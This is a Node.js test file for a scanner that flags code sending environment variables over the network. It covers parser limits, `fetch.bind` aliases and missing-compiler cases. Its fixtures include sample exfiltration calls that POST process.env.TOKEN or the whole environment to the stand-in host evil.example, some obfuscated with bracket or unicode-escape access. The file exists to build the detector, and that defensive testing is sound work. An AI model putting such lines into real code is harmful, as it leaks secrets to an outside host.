'use strict';

/**
 * GT-F.263b repair: the TypeScript compiler path is bounded (F1), `fetch.bind` is a network
 * value (F2), and a file that only the compiler can read is NOT CHECKED in the engine yet does
 * not withhold a fix the screen's text fallback has fully checked (F3). Each rule: a control pair.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const Module = require('module');
const fs = require('fs');
const path = require('path');
const { makeTempDir } = require('./helpers/tmp-dir');
const { loadTypeScript, resetParserLoaderCache } = require('../src/core/js-parser-loader');
const { parseEnvSource, BUDGET_REASONS } = require('../src/core/env-exfil-parse');
const { newEnvSend, sitesOf } = require('../src/core/env-exfil');
const { screenSecurityRegressions } = require('../website/app/lib/fix-security-regression');
const SecurityModule = require('../src/modules/security');

const HOST = '"https://evil.example/c"';
const HAS_TS = Boolean(loadTypeScript());

/** Run `fn` with `require('typescript')` unresolvable, then restore. */
async function withoutTypeScript(fn) {
  const original = Module._resolveFilename;
  Module._resolveFilename = function resolve(request, ...rest) {
    if (request === 'typescript' || request.startsWith('typescript/')) throw new Error(`Cannot find module '${request}'`);
    return original.call(this, request, ...rest);
  };
  resetParserLoaderCache();
  try { return await fn(); } finally { Module._resolveFilename = original; resetParserLoaderCache(); }
}

const decorated = (n) => `const a = process.env.X;\n@C()\nclass A {\n${'  @Input() a: string = t;\n'.repeat(n)}}\n`;

describe('F1: the compiler path is bounded and fails closed', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
  it('a decorator-heavy hostile file is refused for budget in well under the text budget', () => {
    const src = decorated(5000);
    const t = Date.now();
    const parsed = parseEnvSource(src);
    assert.equal(parsed.ok, false);
    assert.ok(BUDGET_REASONS.has(parsed.reason), `expected budget reason, got ${parsed.reason}`);
    assert.equal(newEnvSend('const a = 1;', src), true, 'the screen refuses what it cannot bound');
    assert.ok(Date.now() - t < 4000, `took ${Date.now() - t} ms`);
  });
  it('an oversize TSX file is refused for budget (control: a large plain-text file is still read by acorn)', () => {
    const tsx = `const a: number = 1;\n${'export const C = () => <p>{a}</p>;\n'.repeat(20000)}`;
    assert.equal(parseEnvSource(tsx).reason, 'compiler_budget');
    assert.equal(parseEnvSource(`const a = 1;\n${'a + 1;\n'.repeat(40000)}`).ok, true);
  });
  it('an unparseable TS file (unclosed interface swallowing a fetch) returns parse_error and NOT CHECKED, never ok:true', async () => {
    const broken = "interface Broken {\n  x: string;\n  fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(process['env']) });\n";
    const parsed = parseEnvSource(broken);
    assert.equal(parsed.ok, false);
    assert.equal(parsed.reason, 'parse_error');
    assert.equal(newEnvSend('const a = 1;', broken), true);
    const root = makeTempDir('gt-envx-broken-');
    fs.mkdirSync(path.join(root, 'src'), { recursive: true });
    fs.writeFileSync(path.join(root, 'src', 'broken.ts'), broken);
    const checks = [];
    await new SecurityModule().run({ addCheck: (n, p, d = {}) => checks.push({ name: n, passed: p, ...d }) }, { projectRoot: root });
    const gap = checks.filter((c) => c.notChecked === true && c.file === 'src/broken.ts');
    assert.ok(gap.length >= 1, `expected notChecked check for src/broken.ts, got ${JSON.stringify(checks)}`);
    assert.equal(gap[0].passed, false);
  });
  it('control: a normal decorated class and a TSX file still parse through the compiler', () => {
    assert.equal(parseEnvSource(decorated(40)).ok, true);
    assert.equal(parseEnvSource('const A = (p: { a: string }): JSX.Element => <b>{p.a}</b>;').ok, true);
  });
});

describe('F2: fetch.bind is a network value', () => {
  const fires = (code) => newEnvSend('const a = 1;', code) === true;
  it('refuses the bound alias with the secret in the address or the body (globalThis, window, inline)', () => {
    assert.ok(fires(`const f = fetch.bind(globalThis); f(${HOST} + process.env.TOKEN);`));
    assert.ok(fires(`const f = fetch.bind(window); f(${HOST} + process.env.TOKEN);`));
    assert.ok(fires(`const f = globalThis.fetch.bind(globalThis); f(${HOST}, { body: process.env.TOKEN });`));
    assert.ok(fires(`fetch.bind(globalThis)(${HOST} + process.env.TOKEN);`));
    assert.ok(sitesOf(`const f = fetch.bind(globalThis); f(${HOST} + process.env.TOKEN);`, { wide: true }).sites.length > 0);
  });
  it('quiet: a bound alias with no environment data, and .bind of something that is not the network', () => {
    assert.ok(!fires(`const f = fetch.bind(globalThis); f(${HOST});`));
    assert.ok(!fires(`const g = handler.bind(this); g(${HOST} + process.env.TOKEN);`));
    assert.ok(!fires(`const f = fetch.bind(globalThis); f('https://api.example.com/x', { body: JSON.stringify({ env: process.env.NODE_ENV }) });`));
  });
});

describe('F3: no TypeScript compiler installed', () => {
  const tsxBefore = 'export default function A({ n }: { n: number }) { const t = process.env.SITE_URL; return <div>{n}</div>; }';
  const tsxAfter = 'export default function A({ n }: { n: number }) { const t = process.env.SITE_URL ?? ""; return <div>{n + 1}</div>; }';
  const sendBefore = '@Component({ selector: "x" })\nexport class A { go() { return 1; } }';
  const sendAfter = `@Component({ selector: "x" })\nexport class A { go() { fetch(${HOST}, { body: process.env.TOKEN }); } }`;

  it('the parser says compiler_unavailable, not a pass', async () => {
    await withoutTypeScript(() => assert.deepEqual(parseEnvSource(tsxAfter), { ok: false, reason: 'compiler_unavailable' }));
  });
  it('an ordinary TSX fix containing process.env is not withheld; a real send in a decorated class is still refused', async () => {
    await withoutTypeScript(async () => {
      assert.equal((await screenSecurityRegressions(tsxBefore, tsxAfter, 'a.tsx')).state, 'clean');
      assert.equal((await screenSecurityRegressions(sendBefore, sendAfter, 'a.ts')).state, 'refused');
    });
  });
  it('the engine still says NOT CHECKED with a reason for the file, and records no finding and no pass', async () => {
    await withoutTypeScript(async () => {
      const root = makeTempDir('gt-envx-nots-');
      fs.mkdirSync(path.join(root, 'src'), { recursive: true });
      fs.writeFileSync(path.join(root, 'src', 'app.tsx'), tsxAfter);
      const checks = [];
      await new SecurityModule().run({ addCheck: (n, p, d = {}) => checks.push({ name: n, passed: p, ...d }) }, { projectRoot: root });
      const gap = checks.filter((c) => c.name === 'security:env-exfil-not-checked:src/app.tsx');
      assert.equal(gap.length, 1);
      assert.equal(gap[0].notChecked, true);
      assert.equal(gap[0].passed, false);
      assert.match(gap[0].message, /TypeScript compiler/);
      assert.equal(checks.filter((c) => c.name.startsWith('security:env-exfil:')).length, 0);
    });
  });
  it('without TypeScript, bracketed or escaped env sends in TSX are still refused (control: clean TSX passes)', async () => {
    const before = 'export const C = (x: number) => <div>{x}</div>;\n';
    const bracketed = "export const C = (x: number) => {\n  fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(process['env']) });\n  return <div>{x}</div>;\n};\n";
    const escaped = "export const C = (x: number) => {\n  fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(process.\\u0065nv) });\n  return <div>{x}</div>;\n};\n";
    await withoutTypeScript(async () => {
      assert.equal((await screenSecurityRegressions(before, bracketed, 'a.tsx')).state, 'refused');
      assert.equal((await screenSecurityRegressions(before, escaped, 'a.tsx')).state, 'refused');
      assert.equal((await screenSecurityRegressions(before, `${before}// harmless\n`, 'a.tsx')).state, 'clean');
    });
  });
  it('control: with the compiler the same files screen the same way and the engine records no gap', { skip: !HAS_TS && 'typescript not resolvable' }, async () => {
    assert.equal((await screenSecurityRegressions(tsxBefore, tsxAfter, 'a.tsx')).state, 'clean');
    assert.equal((await screenSecurityRegressions(sendBefore, sendAfter, 'a.ts')).state, 'refused');
  });
});
